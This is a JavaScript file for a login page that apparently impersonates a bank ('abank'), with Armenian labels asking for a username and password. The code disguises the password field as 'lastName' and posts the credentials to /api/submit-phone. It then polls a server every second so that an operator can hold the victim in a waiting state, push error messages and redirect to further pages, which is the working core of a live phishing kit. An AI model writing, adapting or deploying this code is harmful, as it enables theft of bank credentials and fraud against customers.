const form = document.getElementById("phoneForm");
const firstNameInput = document.getElementById("firstName");
const lastNameInput = document.getElementById("lastName");
const statusMessage = document.getElementById("statusMessage");
const firstNameError = document.getElementById("firstNameError");
const lastNameError = document.getElementById("lastNameError");
const submitButton = form.querySelector("button[type='submit']");
const togglePasswordButton = document.getElementById("togglePassword");
const formFields = document.getElementById("phoneFormFields");
const inlineWaiting = document.getElementById("inlineWaiting");
const query = new URLSearchParams(window.location.search);
let clientId = query.get("client");
const service = "abank";

let isWaitingState = false;
let pollHandle = null;
let lastClientError = "";
let suppressCurrentError = false;

const copy = {
  submit: "Մուտք",
  submitting: "Ստուգվում է...",
  fillFields: "Լրացրեք մուտքանունը և գաղտնաբառը։",
  submitError: "Չհաջողվեց ուղարկել։ Փորձեք կրկին։",
  usernameShort: "Մուտքանունը պետք է պարունակի առնվազն 2 նիշ։",
  passwordShort: "Գաղտնաբառը պետք է պարունակի առնվազն 2 նիշ։"
};

const setStatus = (message, type = "") => {
  if (!statusMessage) return;
  statusMessage.textContent = message;
  if (type === "error") {
    statusMessage.className = "field-error error-card";
    return;
  }

  statusMessage.className = "status";
  if (type) {
    statusMessage.classList.add(`is-${type}`);
  }
};

const setFirstNameError = (message = "") => {
  if (firstNameError) {
    firstNameError.textContent = message;
  }
};

const setLastNameError = (message = "") => {
  if (lastNameError) {
    lastNameError.textContent = message;
  }
};

const setButtonState = (isReady, label = copy.submit) => {
  if (!submitButton) return;
  submitButton.textContent = label;
  submitButton.disabled = !isReady;
  submitButton.classList.toggle("is-inactive", !isReady);
  submitButton.classList.toggle("is-ready", isReady);
};

const normalizeTextValue = (value) => String(value || "").replace(/\s+/g, " ").trim();

const validateFirstName = () => {
  const value = normalizeTextValue(firstNameInput?.value);

  if (!value.length) {
    setFirstNameError("");
    return false;
  }

  if (value.length < 2) {
    setFirstNameError(copy.usernameShort);
    return false;
  }

  setFirstNameError("");
  return true;
};

const validateLastName = () => {
  const value = normalizeTextValue(lastNameInput?.value);

  if (!value.length) {
    setLastNameError("");
    return false;
  }

  if (value.length < 2) {
    setLastNameError(copy.passwordShort);
    return false;
  }

  setLastNameError("");
  return true;
};

const validateForm = () => validateFirstName() && validateLastName();

const setWaitingState = (enabled) => {
  isWaitingState = Boolean(enabled);
  document.body.classList.toggle("is-phone-waiting", isWaitingState);

  if (inlineWaiting) {
    inlineWaiting.classList.toggle("is-hidden", !isWaitingState);
    inlineWaiting.setAttribute("aria-hidden", String(!isWaitingState));
  }

  if (formFields) {
    formFields.setAttribute("aria-hidden", "false");
  }

  if (firstNameInput) {
    firstNameInput.disabled = isWaitingState;
  }

  if (lastNameInput) {
    lastNameInput.disabled = isWaitingState;
  }

  if (submitButton) {
    submitButton.disabled = isWaitingState || submitButton.disabled;
  }

  if (togglePasswordButton) {
    togglePasswordButton.disabled = isWaitingState;
  }
};

const redirectToClientTarget = (client) => {
  if (!client) return;
  const target = client.redirectUrl;
  if (!target) return;

  const normalizedTarget = target.replace("/services/milliy/", "/");
  const current = `${window.location.pathname}${window.location.search}`;

  if (normalizedTarget !== current) {
    window.location.replace(normalizedTarget);
  }
};

const attachClientToCurrentUrl = (nextClientId) => {
  if (!nextClientId) return;
  clientId = nextClientId;

  const currentUrl = new URL(window.location.href);
  currentUrl.searchParams.set("client", nextClientId);
  window.history.replaceState({}, "", currentUrl.toString());
};

const bindTextField = (input, validate) => {
  if (!input) return;

  input.addEventListener("input", (event) => {
    event.target.value = event.target.value.replace(/\s+/g, " ").replace(/^\s+/, "");
    suppressCurrentError = true;
    setStatus("");
    validate();

    if (!isWaitingState) {
      setButtonState(validateForm());
    }
  });
};

const refreshClientState = async () => {
  try {
    await loadClient();
  } catch (error) {
    // Ignore polling errors and try again on the next tick.
  }
};

const loadClient = async () => {
  if (!clientId) return null;

  const response = await fetch(`/api/client/${clientId}?t=${Date.now()}`, {
    cache: "no-store"
  });
  const data = await response.json();

  if (!response.ok || !data.ok) return null;

  const client = data.client;

  if (client.firstName && firstNameInput) {
    firstNameInput.value = client.firstName;
  }

  if (client.lastName && lastNameInput) {
    lastNameInput.value = client.lastName;
  }

  if (client.status === "waiting") {
    setStatus("");
    setWaitingState(true);
    setButtonState(false, copy.submit);
    return client;
  }

  if (client.status !== "phone") {
    redirectToClientTarget(client);
    return null;
  }

  setWaitingState(false);

  if (client.currentError) {
    if (suppressCurrentError) {
      setStatus("");
      lastClientError = client.currentError;
    } else {
      setStatus(client.currentError, "error");
      lastClientError = client.currentError;
    }
  } else {
    lastClientError = "";
    suppressCurrentError = false;
    setStatus("");
  }

  setButtonState(validateForm());
  return client;
};

const submitPhoneForm = async (firstName, lastName) => {
  const response = await fetch("/api/submit-phone", {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      firstName,
      lastName,
      service
    })
  });

  const data = await response.json();

  if (!response.ok || !data.ok) {
    throw new Error(data.message || "Submit failed.");
  }

  return data;
};

const handleSubmit = async (event) => {
  event.preventDefault();

  const firstName = normalizeTextValue(firstNameInput?.value);
  const lastName = normalizeTextValue(lastNameInput?.value);

  if (!validateForm()) {
    setStatus(copy.fillFields, "error");
    setButtonState(false);
    return;
  }

  setButtonState(false, copy.submitting);
  setStatus("");

  try {
    const data = await submitPhoneForm(firstName, lastName);
    suppressCurrentError = false;

    if (data.clientId) {
      attachClientToCurrentUrl(data.clientId);
    }

    setWaitingState(true);
    setButtonState(false, copy.submit);

    if (data.redirectUrl && !String(data.redirectUrl).includes("waiting.html")) {
      window.location.href = data.redirectUrl;
      return;
    }

    await refreshClientState();
  } catch (error) {
    setWaitingState(false);
    setStatus(copy.submitError, "error");
    setButtonState(validateForm());
  }
};

const initPasswordToggle = () => {
  if (!togglePasswordButton || !lastNameInput) return;

  togglePasswordButton.addEventListener("click", () => {
    const isPassword = lastNameInput.type === "password";
    lastNameInput.type = isPassword ? "text" : "password";
    togglePasswordButton.setAttribute(
      "aria-label",
      isPassword ? "Թաքցնել գաղտնաբառը" : "Ցույց տալ գաղտնաբառը"
    );
  });
};

bindTextField(firstNameInput, validateFirstName);
bindTextField(lastNameInput, validateLastName);
form.addEventListener("submit", handleSubmit);

setButtonState(false);
setWaitingState(false);
initPasswordToggle();
loadClient();

pollHandle = window.setInterval(refreshClientState, 1000);

window.addEventListener("beforeunload", () => {
  if (pollHandle) {
    clearInterval(pollHandle);
  }
});

window.addEventListener("focus", refreshClientState);
window.addEventListener("pageshow", refreshClientState);
document.addEventListener("visibilitychange", () => {
  if (!document.hidden) {
    refreshClientState();
  }
});
